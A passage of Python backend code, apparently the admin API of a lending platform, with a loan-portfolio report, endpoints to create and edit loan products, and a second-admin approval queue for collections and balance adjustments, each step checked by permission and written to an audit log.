            "count": 0, "principal": 0.0, "outstanding": 0.0})
        entry["count"] += 1
        entry["principal"] += float(loan["amount"])
        entry["outstanding"] += float(loan["outstanding"])
    scores: Dict[str, int] = {}
    for user in q_all("SELECT id FROM users"):
        band = credit_band(credit_score(user["id"]))
        scores[band] = scores.get(band, 0) + 1
    overdue = [{"id": l["id"], "email": (q_get("SELECT email FROM users WHERE id = ?",
                                               l["user_id"]) or {}).get("email"),
                "daysLate": max(0, int((now() - (l["due_at"] or now())) / 86_400_000)),
                "outstanding": float(l["outstanding"]),
                "delegations": q_val("SELECT COUNT(*) FROM delegated_approvals"
                                     " WHERE user_id = ? AND revoked_at IS NULL",
                                     l["user_id"])}
               for l in rows if _loan_is_overdue(l)]
    defaults = [{"id": l["id"], "outstanding": float(l["outstanding"]), "collected": 0.0}
                for l in rows if l["status"] == "defaulted"]
    return {"totals": totals, "perProduct": list(per_product.values()),
            "scores": sorted(scores.items()), "overdue": overdue, "defaults": defaults}


def _product_fields(body: Dict[str, Any]) -> Dict[str, Any]:
    out = {}
    for key in ("name", "asset", "kind", "collateral_assets"):
        if body.get(key) is not None:
            out[key] = str(body[key])[:80]
    for key in ("apr", "term_days", "min_amount", "max_amount", "min_balance_pct",
                "min_tx_count", "min_wallet_age_days", "instalments", "late_fee_pct",
                "grace_days", "collateral_ratio"):
        if body.get(key) is not None:
            out[key] = float(body[key]) if key in ("apr", "min_balance_pct",
                                                   "late_fee_pct", "collateral_ratio") \
                else int(body[key])
    for key in ("require_delegation", "active"):
        if body.get(key) is not None:
            out[key] = 1 if body[key] else 0
    return out


@router.get("/api/admin/loan-products")
async def admin_loan_products(request: Request):
    require_perm(request, "platform.settings")
    rows = q_all("SELECT * FROM loan_products ORDER BY sort, id")
    for row in rows:
        row["active"] = bool(row["active"])
    return {"rows": rows}


@router.post("/api/admin/loan-products")
async def admin_loan_product_create(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "platform.settings")
    fields = _product_fields(body)
    if not fields.get("name") or not fields.get("apr"):
        raise HTTPException(status_code=400, detail="Name and APR are required")
    columns = ", ".join(fields)
    marks = ", ".join("?" for _ in fields)
    pid = q_run(f"INSERT INTO loan_products ({columns}) VALUES ({marks})",
                *fields.values())["id"]
    S.audit(admin["id"], "loan_product.create", pid, fields, ip=_ip(request))
    return {"ok": True, "id": pid}


@router.patch("/api/admin/loan-products/{pid}")
async def admin_loan_product_patch(pid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "platform.settings")
    if not q_get("SELECT id FROM loan_products WHERE id = ?", pid):
        raise HTTPException(status_code=404, detail="Product not found")
    fields = _product_fields(body)
    if fields:
        assignments = ", ".join(f"{key} = ?" for key in fields)
        q_run(f"UPDATE loan_products SET {assignments} WHERE id = ?",
              *fields.values(), pid)
    S.audit(admin["id"], "loan_product.patch", pid, fields, ip=_ip(request))
    return {"ok": True}


# ---------------------------------------------------------------------------
# action queue (second-admin approvals)
# ---------------------------------------------------------------------------
@router.get("/api/admin/actions")
async def admin_actions(request: Request):
    require_perm(request, "users.view")
    rows = []
    for row in q_all("SELECT * FROM actions ORDER BY id DESC LIMIT 200"):
        requester = q_get("SELECT email FROM users WHERE id = ?", row["requested_by"]) or {}
        rows.append({**row, "payload": _json(row["payload"], {}),
                     "approvals": _json(row["approvals"], []),
                     "result": _json(row["result"], None),
                     "requester": requester.get("email")})
    return {"rows": rows}


@router.post("/api/admin/actions/{aid}/approve")
async def admin_action_approve(aid: int, request: Request):
    _require_csrf(request)
    admin = require_perm(request, "actions.approve")
    row = q_get("SELECT * FROM actions WHERE id = ?", aid)
    if not row or row["status"] != "pending":
        raise HTTPException(status_code=409, detail="Action is not pending")
    approvals = _json(row["approvals"], [])
    if row["requested_by"] == admin["id"]:
        raise HTTPException(status_code=403, detail="A different admin must approve")
    if admin["id"] not in approvals:
        approvals.append(admin["id"])
    payload = _json(row["payload"], {})
    result: Dict[str, Any] = {"ok": True}

    if row["type"] == "collect":
        loan = q_get("SELECT * FROM loans WHERE id = ?", payload.get("loanId"))
        if loan:
            amount = min(float(payload.get("amount") or 0), float(loan["outstanding"]))
            outstanding = round(max(0.0, float(loan["outstanding"]) - amount), 2)
            status = "repaid" if outstanding <= 0.005 else "defaulted"
            q_run("UPDATE loans SET outstanding = ?, status = ?, closed_at = ?"
                  " WHERE id = ?", outstanding, status,
                  now() if status == "repaid" else None, loan["id"])
            _notify(loan["user_id"], "transfer", "Collected",
                    f"${amount:,.2f} collected on loan #{loan['id']}.")
            result.update({"collected": amount, "outstanding": outstanding})
    elif row["type"] == "adjust":
        amount = float(payload.get("amount") or 0)
        ledger.credit_balance(row["user_id"], amount, payload.get("kind") or "adjustment",
                              str(payload.get("ref") or ""))
        _notify(row["user_id"], "transfer", "Balance adjusted",
                f"{'+' if amount >= 0 else ''}{amount:,.2f} · {payload.get('note') or ''}")
        result.update({"amount": amount})

    q_run("UPDATE actions SET status = 'executed', approvals = ?, result = ?,"
          " decided_at = ? WHERE id = ?", json.dumps(approvals), json.dumps(result),
          now(), aid)
    S.audit(admin["id"], "action.approve", aid, result, ip=_ip(request))
    return {"ok": True, "result": result}


@router.post("/api/admin/actions/{aid}/reject")
async def admin_action_reject(aid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    admin = require_perm(request, "actions.approve")
    row = q_get("SELECT * FROM actions WHERE id = ?", aid)
    if not row or row["status"] != "pending":
        raise HTTPException(status_code=409, detail="Action is not pending")
    q_run("UPDATE actions SET status = 'rejected', result = ?, decided_at = ?"
          " WHERE id = ?", json.dumps({"reason": body.get("reason")}), now(), aid)
    S.audit(admin["id"], "action.reject", aid, body, ip=_ip(request))
    return {"ok": True}
